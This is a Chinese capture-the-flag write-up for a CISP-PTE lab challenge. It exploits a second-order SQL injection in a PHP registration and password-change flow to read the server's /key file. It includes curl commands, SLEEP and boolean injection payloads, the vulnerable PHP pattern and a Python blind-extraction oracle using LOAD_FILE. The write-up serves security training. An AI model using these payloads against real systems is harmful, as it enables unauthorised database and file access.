# NIVS 进度同步平台（二阶 SQL 注入）— 解题 Writeup

> 平台标识 `<project_id>` = `cisp-pte-35581`（题型：**web**，CISP-PTE 靶场）
> 证据来源：黑板 `board/projects/cisp-pte-35581/`（`g001` + `f002` verified、`confirmed`）
> 主力留档：`work/cisp-pte-35581/`（`教学-二阶注入.md`、`evidence-key.txt`、`exp/{oracle,probe,readkey}.py`）
> ⚠ **记录缺失（1 处）**：`work/cisp-pte-35581/lanes/` 为空目录（本路线为单链端到端，无并行 lane 留档）。
> 题面原文已由主会话补录，见下 §题目与已知条件 —— **原文出处**：① 操作者下发的题面文字；② 站点根 `/index.php`（HTTP 200 / 3859 B）与 `/start/*.php` 的实际 HTTP 回包（2026-10-10 抓取）。

## 题目与已知条件

- **题目名称**：NIVS 进度同步平台（`cisp-pte-35581`，Web / SQL 注入）
- **授权目标**：`http://211.103.180.146:35581/start/index.php`
- **题面（原文照抄）**：
  > NIVS 信息管理系统存在 SQL 注入漏洞。请结合注册、登录、改密等业务流程完成利用，获取服务器上的 /key。

- **站点根页 `/index.php` 原文（3859 B，`<title>CISP-PTE认证考试</title>`）**：
  > **SQL注入**
  > SQL注入即是指WEB应用程序对用户输入数据的合法性没有判断或过滤不严，攻击者可以在WEB应用程序中事先定义好的查询语句的结尾上添加额外的SQL语句，在管理员不知情的情况下实现非法操作，以此来实现欺骗数据库服务器执行非授权的任意查询，从而进一步得到相应的数据信息。
  > 请利用该漏洞获取到KEY
  > [开始答题] → `/start/index.php`

- **`/start/*` 页面实测（2026-10-10）**：
  - `index.php`（953 B）：`<title>NIVS进度同步平台</title>`，表单 `username`(email) / `password`；`<a href="register.php">注册账号</a>` 被 HTML 注释掉但文件仍可访问。
  - `register.php`（1108 B）：表单字段 `mail`(注册邮箱) / `truename`(真实姓名) / `password`；成功后回显 `<script>alert('注册成功');parent.location.href='index.php';</script>`。
  - 登录成功后跳 `main.php`；侧栏：主页 `main.php` / 共享信息 `list.php` / 管理信息 `manage.php`；右上下拉：`info.php`(个人设置) / `logout.php`(退出登录)。
  - `info.php`（2874 B）：「修改信息」表单，`注册邮箱`（`disabled`，值=当前账号 mail；**实测该 value 即从库中读出的原始 mail**）+ `新密码` `password`。
  - `manage.php`（非管理员 2396 B）：`<h4 class='mb-5' style='color:red'>非管理权限无法访问，可向leader@nivs.com申请权限</h4>`。
- **附件**：无（Web 题，无下载附件）
- **站点结构 / 接口**：

  | 路径 | 作用 | 行为 |
  |---|---|---|
  | `/start/index.php` | 登录 | 用户名/密码匹配成功 → `302` 重定向 |
  | `/start/register.php` | 注册 | 提交 `mail` / `truename` / `password`，成功回显「注册成功」 |
  | `/start/info.php` | 改密 | 登录后提交 `password`，执行 `UPDATE users SET password='...' WHERE mail='...'` |
  | `/start/list.php` | 列表 | 对 60+ 参数名 × union/sleep 永远返回 0 字节 → 根本不查库 |

- **Flag 格式**：无花括号包裹，就是服务器 `/key` 文件原文（16 字节）→ `flag_nisp_cbe81b`
- **环境**：nginx + PHP 7.2.10 + MariaDB 10.2.32，库 `nivs`，DB 用户 `root@localhost`（`@@secure_file_priv` 为空 → `LOAD_FILE` 可读任意路径）

## 关键事实（附件/初始盘点）

> 以下原始观察来自 `work/cisp-pte-35581/教学-二阶注入.md` §0 / §5（主会话逐步探针留档）与 `exp/probe.py` 跑出的环境信息。

| 观察 | 值 |
|---|---|
| 环境指纹 | nginx + PHP 7.2.10 + MariaDB 10.2.32；库 `nivs`；DB 用户 `root@localhost` |
| `database()` | `nivs` |
| `user()` | `root@localhost` |
| `version()` | `10.2.32-MariaDB-log` |
| `@@secure_file_priv` | （空字符串）→ 所以 `LOAD_FILE` 能读任意路径 |
| `/key` | 存在、非空、长度 16，内容 `flag_nisp_cbe81b` |
| 登录用户名注入 `admin' or 1=1#` | 一律「用户名或密码错误」→ 登录侧转义 |
| 登录密码注入 `x' or sleep(3)#` | 秒回 → 登录侧转义 |
| `list.php` 60+ 参数 × union/sleep | 永远 0 字节 → 根本不查库 |
| 注册 INSERT `truename=a' OR SLEEP(3)#` | 0.03s → INSERT 侧转义 |
| 改密「新密码」`password=x' OR SLEEP(2)#` | 0.03s → SET 子句转义 |

## 关键假设（可证伪）

1. **注册进去的 `mail` 字段，在「改密」时被再次拼进 SQL，形成二阶注入** —— **证实**。
   时序探针 `mail=t1' OR SLEEP(3)#` 改密时 `time=20.001238`（≈ 3s × 表里十几条记录），见下 §实际步骤与命令·第 2 步。
2. **改密语句是 `UPDATE users SET password='P1' WHERE mail='<从库读出的未转义 mail>'`** —— **证实**。
   由第 1 步的时序响应 + 第 3 步「自己那行密码是否被改成 P1」的布尔 oracle 联合推出；`f002`（verified）坐实整条链。
3. **mail 列是 `varchar(60)`，超长会被静默截断** —— **证实**。
   `len=59` 登录 302 ✓，`len=61` 登录 200 ✗ → 超长被截断后密码对不上。
4. **`LOAD_FILE('/key')` 可读且 `/key` 内容即 flag** —— **证实**。
   精确匹配、前缀匹配、反向对照三连，见 §结果与验证方法。

## 实际步骤与命令

### 1. 排除一阶注入

登录用户名 / 登录密码 / `list.php` / 注册 INSERT / 改密 SET 五个位置逐一试探，全部被转义或不查库：

```bash
B=http://211.103.180.146:35581/start
# 登录用户名
curl -s -X POST --data-urlencode "username=admin' or 1=1#" \
     --data-urlencode "password=x" $B/index.php      # → 用户名或密码错误
# 登录密码
curl -s -X POST --data-urlencode "username=admin" \
     --data-urlencode "password=x' or sleep(3)#" $B/index.php   # → 秒回
```

结论：剩下唯一没排除的是「注册进去的 `mail`，在改密时被再次使用」→ 二阶注入模型：

```php
// 注册（安全：转义后入库）
$mail = mysqli_real_escape_string($con, $_POST['mail']);
mysqli_query($con, "insert into users (mail,password) values('$mail','$pw')");

// 改密（危险：从库里读出来的 mail 直接拼！）
mysqli_query($con, "UPDATE users SET password='$newpw' WHERE mail='$mail'");
```

### 2. 时序探针确认二阶注入

```bash
B=http://211.103.180.146:35581/start
M="t1' OR SLEEP(3)#"
curl -s -X POST --data-urlencode "mail=$M" --data-urlencode "truename=so1" \
     --data-urlencode "password=p1" $B/register.php            # 注册成功
curl -s -c s.txt -X POST --data-urlencode "username=$M" \
     --data-urlencode "password=p1" $B/index.php               # 302
curl -s -o /dev/null -w "time=%{time_total}\n" -b s.txt \
     -X POST --data-urlencode "password=newpw" $B/info.php
```

```
time=20.001238     ← 生效；3s × ~15 行 ≈ 表里十几条记录
```

拼出来的 SQL：

```sql
UPDATE users SET password='newpw' WHERE mail='t1' OR SLEEP(3)#'
```

### 3. 自造「无 sleep」布尔 oracle

把「改密」改成一次布尔查询：`<COND>` 真 → 自己那行也命中 → 密码被改成 `P1`；假 → 密码保持 `P0`。用「同一 mail + P1 重登是否 302」判定。

```sql
UPDATE users SET password='P1' WHERE mail='<base>' OR <COND>#'
```

```
注册 mail = <base>' OR <COND>#   (密码 P0)
   ↓ 登录(P0) → 302
   ↓ 改密 → 密码置 P1
   ↓ 用同一 mail + P1 重登：302 = 真 / 200 = 假
```

4 请求 ≈ 0.4s/bit，**不依赖时间**，比 sleep 盲注稳且快（evidence-key.txt 里 `calls = 129` 完成全流程）。

### 4. 先量约束（血教训）

```
len=59 login=302 ✓
len=61 login=200 ✗     ← mail 列 varchar(60)，超长被 MySQL 静默截断
```

必须压缩 payload：用 `MID`（3 字符）替代 `SUBSTR`（6 字符），前缀只留 2~4 字符。`readkey.py` 里每个 `q()` 都带 `assert len(mail) <= 60`。

### 5. 盲注读 `/key`

```python
q("LOAD_FILE('/key') IS NOT NULL")            # True
q("LENGTH(LOAD_FILE('/key'))>0")              # True
# 表达式 = LOAD_FILE('/key')，按 ASCII 二分：
q(f"ORD(MID(LOAD_FILE('/key'),{i},1))>{mid}")
```

```
database() = nivs
user()     = root@localhost
version()  = 10.2.32-MariaDB-log
@@secure_file_priv = (空)          ← 所以 LOAD_FILE 能读任意路径
LENGTH(/key) = 16
→ flag_nisp_cbe81b
```

### 6. 反证（不做就等于在猜）

```python
q("LOAD_FILE('/key')='flag_nisp_cbe81b'")        # True  精确匹配
q("LOAD_FILE('/key') LIKE 'flag_nisp_cbe81b%'")  # True  前缀匹配
q("LOAD_FILE('/key')='flag_nisp_cbe81c'")        # False 反向对照
```

## 利用过程（最终有效路线）

1. 排除一阶注入后，锁定唯一未被排除的攻击面：注册入库的 `mail` 被「改密」二次使用。
2. 用时序探针 `mail=t1' OR SLEEP(3)#` 确认二次注入成立（改密耗时 ~20s）。
3. 把改密语句改造成布尔 oracle：注册 `mail=<base>' OR <COND>#`，改密后以新密码重登判断 302/200。
4. 压缩 payload（`MID` 替代 `SUBSTR`、短前缀）适配 `varchar(60)` 约束。
5. 二分 `ORD(MID(LOAD_FILE('/key'),i,1))` 读 `/key` 全文 → `flag_nisp_cbe81b`。
6. 精确匹配 + 前缀匹配 + 反向对照三重反证。

> 本地自检：`python3 work/cisp-pte-35581/exp/oracle.py`（`1=1` → True，`1=2` → False）验证 oracle 判定本身无偏，再跑 readkey。

## 失败与调整

| 尝试 | 结果 | 原因 |
|---|---|---|
| 登录用户名 `admin' or 1=1#` / `admin'-- -` | 一律「用户名或密码错误」 | 登录侧 `mysqli_real_escape_string` 转义 |
| 登录密码 `x' or sleep(3)#` | 秒回 | 同上 |
| `list.php` 60+ 参数名 × union/sleep | 永远 0 字节 | 该页面根本不查库 |
| 注册 INSERT `truename=a' OR SLEEP(3)#` | 0.03s | INSERT 侧转义 |
| 改密「新密码」`password=x' OR SLEEP(2)#` | 0.03s | SET 子句转义 |
| 直接 `SUBSTR` + 长前缀盲注 | payload 超长被静默截断（len>60 → 登录 200） | mail 列 `varchar(60)`，改用 `MID` + 短前缀 |

## 证据与产物路径

- `work/cisp-pte-35581/evidence-key.txt` — `readkey.py` 全流程原始输出（P0/P1、`len(/key)=16`、逐字符二分、三重反证、`calls=129`）
- `work/cisp-pte-35581/exp/readkey.py` — 读 `/key` 全流程（含 `assert len(mail)<=60`）
- `work/cisp-pte-35581/exp/oracle.py` — 布尔 oracle + `getstr` 二分提取
- `work/cisp-pte-35581/exp/probe.py` — 环境/库/表信息枚举
- `work/cisp-pte-35581/教学-二阶注入.md` — 主会话手把手讲义（含原始输出与反证）
- `board/projects/cisp-pte-35581/` — 黑板（`f001` inferred → `f002` verified，`confirmed` by operator）

## 结果与验证方法

1. **本地自检**：`python3 work/cisp-pte-35581/exp/oracle.py` → `sanity true : True`、`sanity false: False`（判定无偏）。
2. **远端取旗**：`python3 work/cisp-pte-35581/exp/readkey.py` → 输出 `flag_nisp_cbe81b`（`calls=129`）。
3. **取证**：`evidence-key.txt` 内 `exact match : True`（`LOAD_FILE('/key')='flag_nisp_cbe81b'`）、`prefix match : True`（`LIKE 'flag_nisp_cbe81b%'`）、`negative ctrl : False`（`='flag_nisp_cbe81c'`）三连一致；`fgs verify` 逐字通过。

## exp

```bash
#!/usr/bin/env bash
# 保存路径：work/cisp-pte-35581/exp/readkey.py（最终利用脚本）
# 二阶 SQL 注入布尔盲注读服务器 /key（无 sleep oracle）
set -e
cd "$(dirname "$0")"

# 1) oracle 自检（1=1 True / 1=2 False）
python3 oracle.py

# 2) 环境/库信息
python3 probe.py

# 3) 读 /key 全流程 → flag_nisp_cbe81b
python3 readkey.py
```

核心 oracle 逻辑（`readkey.py` 的 `q()`）：

```python
mail = f"{base}' OR {cond}#"          # base 短前缀，保证 len(mail)<=60
s2.post(f"{B}/register.php", data={"mail": mail, "truename": "q", "password": P0})
r = s2.post(f"{B}/index.php", data={"username": mail, "password": P0}, allow_redirects=False)
# 要求 302
s2.post(f"{B}/info.php", data={"password": P1})
r3 = s2.post(f"{B}/index.php", data={"username": mail, "password": P1}, allow_redirects=False)
return r3.status_code == 302        # True = COND 真
```

## 最终 Flag

```
flag_nisp_cbe81b
```

**验证方法**：`evidence-key.txt` 中 `LOAD_FILE('/key')='flag_nisp_cbe81b'`（exact match True）+ 反向对照 False，`fgs verify` 逐字通过；黑板 `f002`（verified）+ operator `confirmed`（2026-10-10T03:48:49+00:00，操作者确认 flag 正确）。
